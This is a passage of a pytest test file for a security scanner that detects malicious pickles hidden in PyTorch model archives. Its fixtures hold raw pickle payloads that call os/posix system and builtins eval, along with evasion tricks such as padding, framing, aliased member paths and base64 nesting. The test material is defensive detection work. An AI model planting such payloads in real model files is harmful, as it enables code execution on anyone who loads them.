    ) -> bool:
        nonlocal calls
        calls += 1
        return original(
            value,
            fail_closed_on_candidate_budget=fail_closed_on_candidate_budget,
            nested_literal_depth=nested_literal_depth,
            search_end=search_end,
            initial_candidate_offset=initial_candidate_offset,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
        )

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_literal_value_has_raw_nested_security_pickle",
        staticmethod(counted_literal_scan),
    )

    benign_literals = b"C\x00" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES * 4)
    malicious_payload = b"cos\nsystem\n)R."
    malicious_literal = b"B" + len(malicious_payload).to_bytes(4, "little") + malicious_payload + b"."

    assert (
        PyTorchZipScanner._raw_nested_window_has_literal_security_stream(
            benign_literals,
            0,
            len(benign_literals),
        )
        is False
    )
    benign_calls = calls
    assert benign_calls <= 2
    assert (
        PyTorchZipScanner._raw_nested_window_has_literal_security_stream(
            benign_literals + malicious_literal,
            0,
            len(benign_literals + malicious_literal),
        )
        is True
    )


def test_pytorch_zip_later_windows_share_recursive_literal_span_coverage(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0
    original = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle

    def counted_literal_scan(
        value: bytes,
        *,
        fail_closed_on_candidate_budget: bool = True,
        nested_literal_depth: int = 0,
        search_end: int | None = None,
        initial_candidate_offset: int | None = None,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
    ) -> bool:
        nonlocal calls
        calls += 1
        return original(
            value,
            fail_closed_on_candidate_budget=fail_closed_on_candidate_budget,
            nested_literal_depth=nested_literal_depth,
            search_end=search_end,
            initial_candidate_offset=initial_candidate_offset,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
        )

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_literal_value_has_raw_nested_security_pickle",
        staticmethod(counted_literal_scan),
    )

    long_probe_bytes = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    payload = (b"!" * (long_probe_bytes + 1024)) + b"c!"
    payload += (b"!" * (long_probe_bytes + 1024)) + b"c!"
    literal = b"B" + len(payload).to_bytes(4, "little") + payload + b"."
    value = (b"!" * (long_probe_bytes + 512)) + literal

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_has_later_structural_signal(
            value,
            parse_budget_remaining=[pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
            search_start=0,
        )
        is False
    )
    assert calls <= 2


def test_pytorch_zip_prior_window_inst_name_parse_fails_closed_after_budget() -> None:
    value = b"x" * 64 + b"i" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES * 4)
    parse_budget_remaining = [0]

    assert (
        PyTorchZipScanner._raw_nested_proto0_inst_with_prior_window_mark_seen(
            value,
            0,
            pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
            parse_budget_remaining,
        )
        is True
    )


def test_pytorch_zip_structural_fallback_bounds_markless_proto0_inst_searches() -> None:
    value = b"ia\nb\n" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    parse_budget_remaining = [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES]

    assert PyTorchZipScanner._raw_nested_proto0_inst_ref_seen(value, parse_budget_remaining) is True
    assert parse_budget_remaining == [0]


def test_pytorch_zip_discovery_skips_scalar_literal_raw_nested_near_match(tmp_path: Path) -> None:
    _assert_headerless_byte_near_match(
        tmp_path,
        ("referenced_scalar_literal_raw_nested_near_match.pt"),
        (b"S'AAAAAAco\\x0asafe\\x0a)X.BBBB'\n."),
        (b" "),
    )


def test_pytorch_zip_discovery_scans_malformed_separator_unicode_literal_nested_pickle(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_malformed_separator_unicode_literal_nested_pickle.pt"
    encoded = base64.b64encode(b"cbuiltins\neval\n(S'1'\ntR.")
    storage_blob = b"N.!V" + encoded + b"\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.rule_code == "S601" and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_marks_repeated_trivial_streams_filling_expanded_probe_incomplete(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_repeated_streams_fill_expanded_probe.pt"
    storage_blob = (b"N." * 32768) + _malicious_eval_pickle_payload()
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    discovery_check = next(check for check in result.checks if check.name == "Pickle Discovery")
    assert discovery_check.status == CheckStatus.FAILED
    assert discovery_check.details["zip_entries"] == ["archive/data/0"]
    assert discovery_check.details["entries"][0]["exception_type"] == "ValueError"


def test_pytorch_zip_complete_stream_check_bounds_repeated_trivial_streams_after_padding() -> None:
    sample = b"N." + (b"\x00" * (256 * 1024 - len(b"N."))) + (b"I1\n." * (768 * 1024 // 4))

    start = time.time()
    assert PyTorchZipScanner._has_complete_pickle_stream_without_frame_stop_overrun(sample) is False
    elapsed = time.time() - start

    assert elapsed < 2.0


def test_pytorch_zip_trailing_candidate_consumes_repeated_trivial_streams_before_suffix_parse(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    original = PyTorchZipScanner._trivial_complete_pickle_prefix_trailing

    counted_trivial_prefix_trailing = create_autospec(original, side_effect=original)

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_trivial_complete_pickle_prefix_trailing",
        staticmethod(counted_trivial_prefix_trailing),
    )

    assert PyTorchZipScanner._trailing_pickle_candidate_needs_more_bytes(b"N." * 32768) is False
    assert counted_trivial_prefix_trailing.call_count == 0


def test_pytorch_zip_discovery_scans_persid_after_trivial_prefix_crossing_probe_boundary(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_long_persid_pickle.pt"
    storage_blob = b"N.P" + (b"A" * 4093) + b"\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata.get("pickle_verdict") == "suspicious"


@pytest.mark.parametrize("trailing_payload", [b"Pexternal-storage-key\n.", b"\x82\x01."])
def test_pytorch_zip_discovery_scans_security_relevant_pickle_after_trivial_scalar_prefix(
    tmp_path: Path,
    trailing_payload: bytes,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_security_relevant_pickle.pt"
    storage_blob = b"N." + trailing_payload
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata.get("pickle_verdict") == "suspicious"


def test_pytorch_zip_discovery_scans_frame_first_pickle_after_trivial_scalar_prefix(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_frame_first_pickle.pt"
    payload = b"cbuiltins\neval\n(S'print(1)'\ntR."
    storage_blob = b"N." + b"\x95" + len(payload).to_bytes(8, "little") + payload
    _assert_referenced_storage_critical(model_path, storage_blob)


@pytest.mark.parametrize(
    "storage_blob",
    [
        pytest.param(b"N." + (b"\x00" * 8194), id="empty-trailing-padding"),
        pytest.param(b"N.N" + (b"\xff" * 8193), id="single-start-opcode-noise"),
        pytest.param(b"N.X" + (b"\xff" * 8193), id="length-prefixed-noise"),
        pytest.param(b"N.S'" + (b"A" * 8191), id="string-operand-noise"),
        pytest.param(b"N.V" + (b"A" * 8193), id="unicode-operand-noise"),
        pytest.param(b"N.c" + (b"\xff" * 8192), id="global-operand-noise"),
        pytest.param(b"N.P" + (b"\xff" * 8192), id="persistent-id-operand-noise"),
        pytest.param(b"N." * 600, id="repeated-empty-streams"),
        pytest.param(b"I1\n." * 600, id="repeated-int-literal-streams"),
        pytest.param((b"N." * 2048) + (b"\x00" * 4096), id="prefix-length-repeated-empty-streams"),
    ],
)
def test_pytorch_zip_discovery_skips_trivial_prefix_tensor_noise(
    tmp_path: Path,
    storage_blob: bytes,
) -> None:
    _assert_headerless_opcode_near_match(tmp_path, storage_blob, ("referenced_scalar_prefix_tensor_noise.pt"))


def test_pytorch_zip_discovery_skips_large_nul_padding_storage_blob(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_large_nul_padding_storage.pt"
    storage_blob = b"N." + (b"\x00" * ((600 * 1024) - len(b"N.")))
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert "pytorch_zip_pickle_discovery_incomplete" not in result.metadata.get("scan_outcome_reasons", [])
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def test_pytorch_zip_discovery_does_not_route_size_mismatched_benign_storage_blob(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_size_mismatched_benign_storage.pt"
    storage_blob = _binary_magic_tensor_storage_bytes()
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _pytorch_storage_persistent_id_payload("0"))
        zip_file.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert result.metadata.get("pickle_verdict") == "suspicious"
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert any(
        issue.rule_code == "S212"
        and issue.severity == IssueSeverity.WARNING
        and issue.details.get("pickle_filename") == "archive/data.pkl"
        for issue in result.issues
    )
    assert not any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_skips_referenced_storage_blob_binary_magic_without_opcode(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_storage_binary_magic_bytes.pt"
    storage_blob = _binary_magic_tensor_storage_bytes()
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def test_pytorch_zip_discovery_skips_referenced_storage_blob_frame_first_without_opcode(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_frame_first_raw_bytes.pt"
    storage_blob = _frame_first_raw_storage_bytes()
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def test_pytorch_zip_discovery_trusts_protocol0_storage_persid(tmp_path: Path) -> None:
    model_path = tmp_path / "protocol0_referenced_storage.pt"
    storage_blob = _pickleish_tensor_storage_bytes()
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr(
            "archive/data.pkl",
            _pytorch_storage_protocol0_persistent_id_payload(
                "0",
                size=_float_storage_element_count_for_bytes(storage_blob),
            ),
        )
        zip_file.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_trusts_torch_storage_untyped_storage(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_untyped_storage_pickleish_bytes.pt"
    storage_blob = _pickleish_tensor_storage_bytes()
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr(
            "archive/data.pkl",
            _pytorch_storage_persistent_id_payload(
                "0",
                storage_module="torch.storage",
                storage_name="UntypedStorage",
                size_opcode=_pickle_binint(len(storage_blob)),
            ),
        )
        zip_file.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert any(
        check.details.get("trusted_pytorch_archive_context") is True and check.details.get("pytorch_storage_key") == "0"
        for check in result.checks
    )
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


@pytest.mark.parametrize(
    "payload",
    [
        _malicious_proto0_system_payload(),
        _large_proto0_system_payload(),
        _malicious_eval_pickle_payload(),
        _large_framed_malicious_eval_pickle_payload(),
        _large_length_prefixed_malicious_eval_pickle_payload(),
    ],
)
def test_pytorch_zip_discovery_scans_referenced_storage_blob_when_it_is_a_pickle(
    payload: bytes,
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_payload.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _pytorch_storage_persistent_id_payload("0"))
        zip_file.writestr("archive/data/0", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_scans_size_mismatched_storage_blob_on_hidden_pickle_path(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_size_mismatched_storage_payload.pt"
    hidden_payload = b"S'" + (b"A" * 5000) + b"'\n" + b"cposix\nsystem\n(S'echo hidden'\ntR."
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _pytorch_storage_persistent_id_payload("0"))
        zip_file.writestr("archive/data/0", hidden_payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_scans_referenced_storage_blob_with_truncated_frame(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_protocol_less_frame.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _pytorch_storage_persistent_id_payload("0"))
        zip_file.writestr("archive/data/0", _protocol_less_framed_malicious_storage_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_scans_referenced_storage_blob_with_frame_first_large_pickle(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_frame_first_pickle.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _pytorch_storage_persistent_id_payload("0"))
        zip_file.writestr("archive/data/0", _frame_first_large_malicious_eval_pickle_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("pickle_filename") == "archive/data/0"
        and "eval" in issue.message.lower()
        for issue in result.issues
    )


@pytest.mark.parametrize(
    "data_pkl_payload",
    [
        _pytorch_storage_protocol0_persistent_id_payload("0", size="9" * 128),
        _pytorch_storage_persistent_id_payload("0", size_opcode=b"\x88"),
    ],
    ids=["oversized-protocol0-count", "bool-binpersid-count"],
)
def test_pytorch_zip_discovery_long_probes_invalid_count_storage_with_frame_first_pickle(
    data_pkl_payload: bytes,
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_invalid_count_frame_first_pickle.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", data_pkl_payload)
        zip_file.writestr("archive/data/0", _frame_first_large_malicious_eval_pickle_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert not any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("pickle_filename") == "archive/data/0"
        and "eval" in issue.message.lower()
        for issue in result.issues
    )


@pytest.mark.parametrize("storage_member", [r"archive\data\0", "/archive/data/0"])
def test_pytorch_zip_discovery_scans_noncanonical_referenced_storage_aliases(
    storage_member: str,
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_alias_payload.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _pytorch_storage_persistent_id_payload("0"))
        _writestr_preserving_member_name(zip_file, storage_member, _malicious_proto0_system_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    if storage_member.startswith("/"):
        assert any(
            issue.rule_code == "S405" and issue.details.get("entry") == storage_member for issue in result.issues
        )
        assert not any(
            check.details.get("trusted_pytorch_archive_context") is True
            and check.details.get("pytorch_storage_key") == "0"
            for check in result.checks
        )
        return

    reported_storage_member = storage_member
    if reported_storage_member not in result.metadata["pickle_files"]:
        reported_storage_member = storage_member.replace("\\", "/")
    assert reported_storage_member in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == reported_storage_member
        for issue in result.issues
    )


@pytest.mark.parametrize(
    ("data_pkl_payload", "include_version", "expected_reason"),
    [
        (_pytorch_storage_persistent_id_payload("1"), True, "pytorch_zip_storage_reference_missing_members"),
        (_fake_byte_storage_persistent_id_payload("0"), True, None),
        (_pytorch_storage_persistent_id_payload("0", storage_name="FakeStorage"), True, None),
        (_pytorch_storage_protocol0_persistent_id_payload("0", storage_qualname="torch.FakeStorage"), True, None),
        (_pytorch_storage_protocol0_persistent_id_payload("0", size="9" * 128), True, None),
        (_pytorch_storage_persistent_id_payload("0", size_opcode=b"\x88"), True, None),
        (_pytorch_storage_persistent_id_payload_with_extra_field("0"), True, None),
        (_pytorch_storage_persistent_id_payload("0")[:-1], True, "pytorch_zip_storage_reference_validation_incomplete"),
        (_pytorch_storage_persistent_id_payload("0"), False, None),
    ],
)
def test_pytorch_zip_discovery_scans_untrusted_storage_lookalike_pickles(
    data_pkl_payload: bytes,
    include_version: bool,
    expected_reason: str | None,
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "untrusted_storage_pickle.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        if include_version:
            zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", data_pkl_payload)
        zip_file.writestr("archive/data/0", _malicious_proto0_system_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )
    if expected_reason is not None:
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert expected_reason in result.metadata["scan_outcome_reasons"]


def test_pytorch_zip_data_pkl_keeps_unvalidated_storage_pid_warning(tmp_path: Path) -> None:
    model_path = tmp_path / "string_storage_pid.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _string_storage_type_persistent_id_payload("0"))
        zip_file.writestr("archive/data/0", b"\x00" * 16)

    result = PyTorchZipScanner().scan(str(model_path))

    assert not any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert any(
        issue.details.get("pickle_rule_code") == "PERSISTENT_ID"
        and issue.details.get("pickle_filename") == "archive/data.pkl"
        for issue in result.issues
    )


def _legacy_torchscript_v1_tensor_state(*, foreign_second_id: bool) -> bytes:
    payload = b"\x80\x02" + _pickle_global("__torch__", "Module") + b"q\x00)\x81}("
    for key, parameter in ((b"0", b"weight"), (b"1", b"bias")):
        storage_tag = b"foreign" if foreign_second_id and key == b"1" else b"storage"
        payload += (
            _pickle_binunicode(parameter)
            + _pickle_global("torch._utils", "_rebuild_tensor_v2")
            + b"(("
            + _pickle_binunicode(storage_tag)
            + _pickle_global("torch", "FloatStorage")
            + _pickle_binunicode(key)
            + _pickle_binunicode(b"cpu")
            + b"K\x08NtQ"  # eight floats with no legacy view metadata
            + b"K\x00"
            + _pickle_int_tuple((8,))
            + _pickle_int_tuple((1,))
            + b"\x89"
            + _pytorch_empty_ordered_dict_reduce_expr()
            + b"tR"
        )
    return payload + b"ubq\x01."


@pytest.mark.parametrize("case", ["canonical", "size", "foreign-second-id", "version"])
def test_legacy_torchscript_v1_storage_ids_require_the_whole_archive_proof(tmp_path: Path, case: str) -> None:
    path = tmp_path / "module.ot"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("model/version", b"2\n" if case == "version" else b"1\n")
        archive.writestr(
            "model/code/__torch__.py",
            "class Module(Module):\n  __parameters__ = ['weight', 'bias']\n",
        )
        archive.writestr(
            "model/data.pkl",
            _legacy_torchscript_v1_tensor_state(foreign_second_id=case == "foreign-second-id"),
        )
        archive.writestr("model/data/0", b"cos\nsystem\n(S'test'\ntR.".ljust(32, b"\x00"))
        archive.writestr("model/data/1", bytes(31 if case == "size" else 32))

    result = PyTorchZipScanner().scan(str(path))

    assert any(issue.details.get("associated_global") == "__torch__.Module" for issue in result.issues)
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "model/data/0"
        for issue in result.issues
    )
    assert any(
        issue.details.get("pickle_rule_code") == "PERSISTENT_ID"
        and issue.details.get("pickle_filename") == "model/data.pkl"
        for issue in result.issues
    ) is (case != "canonical")
    assert any(
        check.status == CheckStatus.PASSED
        and check.details.get("trusted_pytorch_archive_context") is True
        and check.details.get("pytorch_storage_key") == "0"
        for check in result.checks
    ) is (case == "canonical")


@pytest.mark.parametrize("storage_size", [24, 23])
def test_large_state_pid_validation_keeps_hidden_member_and_coverage_checks(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, storage_size: int
) -> None:
    monkeypatch.setattr(pytorch_zip_scanner_module, "_PYTORCH_STORAGE_TRUST_MAX_OPCODES", 4)
    monkeypatch.setattr(pytorch_zip_scanner_module._picklescan_api, "_PYTORCH_STORAGE_TRUST_MAX_OPCODES", 4)
    model_path = tmp_path / "state.pt"
    hidden_pickle = b"cos\nsystem\n(S'x'\ntR."
    with zipfile.ZipFile(model_path, "w") as archive:
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/data.pkl", _pytorch_rebuild_tensor_v2_payload())
        archive.writestr("archive/data/0", hidden_pickle.ljust(storage_size, b"\x00"))

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(issue.details.get("pickle_rule_code") == "PERSISTENT_ID" for issue in result.issues) is (
        storage_size != 24
    )
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_storage_reference_validation_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_marks_storage_reference_opcode_budget_incomplete(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    monkeypatch.setattr(
        "modelaudit.scanners.pytorch_zip_scanner._PYTORCH_STORAGE_TRUST_MAX_OPCODES",
        4,
    )
    model_path = tmp_path / "storage_reference_opcode_budget.pt"
    data_pkl_payload = b"\x80\x04" + (b"N" * 8) + _pytorch_storage_persistent_id_payload("0")[2:]
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", data_pkl_payload)
        zip_file.writestr("archive/data/0", _malicious_proto0_system_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_storage_reference_validation_incomplete" in result.metadata["scan_outcome_reasons"]
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_storage_reference_total_budget_keeps_blob_scan(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    monkeypatch.setattr(
        PyTorchZipScanner,
        "MAX_STORAGE_REFERENCE_TOTAL_DATA_PICKLE_BYTES",
        len(_pytorch_storage_persistent_id_payload("0")) + 1,
    )
    model_path = tmp_path / "storage_reference_total_budget.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        for index in range(2):
            prefix = f"archive{index}/"
            zip_file.writestr(f"{prefix}version", "3\n")
            zip_file.writestr(f"{prefix}byteorder", "little")
            zip_file.writestr(f"{prefix}data.pkl", _pytorch_storage_persistent_id_payload("0"))
            zip_file.writestr(f"{prefix}data/0", _malicious_proto0_system_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_storage_reference_validation_incomplete" in result.metadata["scan_outcome_reasons"]
    assert "archive1/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive1/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_storage_reference_validation_checks_timeout_between_data_pkls(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "storage_reference_timeout.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        for index in range(2):
            prefix = f"archive{index}/"
            zip_file.writestr(f"{prefix}version", "3\n")
            zip_file.writestr(f"{prefix}byteorder", "little")
            zip_file.writestr(f"{prefix}data.pkl", _pytorch_storage_persistent_id_payload("0"))
            zip_file.writestr(f"{prefix}data/0", b"\x00" * 8)

    scanner = PyTorchZipScanner()
    storage_reads: list[str] = []
    original_read_member_bytes = scanner._read_member_bytes

    def read_member_bytes(
        zip_file: zipfile.ZipFile,
        name: str | zipfile.ZipInfo,
        *,
        phase: str,
        result: ScanResult,
        max_bytes: int | None = None,
    ) -> bytes:
        if phase == "pytorch_storage_pickle_discovery":
            storage_reads.append(PyTorchZipScanner._get_zip_member_name(name))
        return original_read_member_bytes(zip_file, name, phase=phase, result=result, max_bytes=max_bytes)

    def check_timeout() -> None:
        if storage_reads:
            raise TimeoutError("storage reference validation deadline exceeded")

    monkeypatch.setattr(scanner, "_read_member_bytes", read_member_bytes)
    monkeypatch.setattr(scanner, "_check_timeout", check_timeout)

    result = scanner.scan(str(model_path))

    assert storage_reads == ["archive0/data.pkl"]
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_scan_timeout" in result.metadata["scan_outcome_reasons"]


@pytest.mark.integration
@pytest.mark.slow
def test_pytorch_zip_pinned_pid_storage_member_qa(tmp_path: Path) -> None:
    """Pinned PiD storage bytes must not be scanned as a follow-on pickle stream."""
    if os.environ.get("MODELAUDIT_RUN_HF_E2E") != "1":
        pytest.skip("Set MODELAUDIT_RUN_HF_E2E=1 to download and scan the pinned Hugging Face checkpoint")

    model_path = _pinned_pid_member_slice(tmp_path)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["pickle_files"] == ["siglip2_decoder/data.pkl"]
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_storage_reference_missing_members" in result.metadata["scan_outcome_reasons"]
    assert not any(issue.details.get("pickle_filename") == "siglip2_decoder/data/356" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "siglip2_decoder/data/356" for check in result.checks)
    assert not any(
        check.details.get("pickle_rule_code") == "EXTENSION_REF"
        and check.location is not None
        and "siglip2_decoder/data/356" in check.location
        for check in result.checks
    )
    assert not any(
        issue.details.get("pickle_rule_code") == "EXTENSION_REF"
        and issue.location is not None
        and "siglip2_decoder/data/356" in issue.location
        for issue in result.issues
    )


def test_pytorch_zip_discovery_ignores_benign_pickleish_text_with_data_pkl(tmp_path: Path) -> None:
    """Text that starts with protocol-0-looking bytes should not become a hidden pickle false positive."""
    model_path = tmp_path / "benign_pickleish_text.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zip_file.writestr("archive/notes", b"cat is a category label, not a GLOBAL opcode stream")
        zip_file.writestr("archive/data/0", b"\x00" * 1024)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
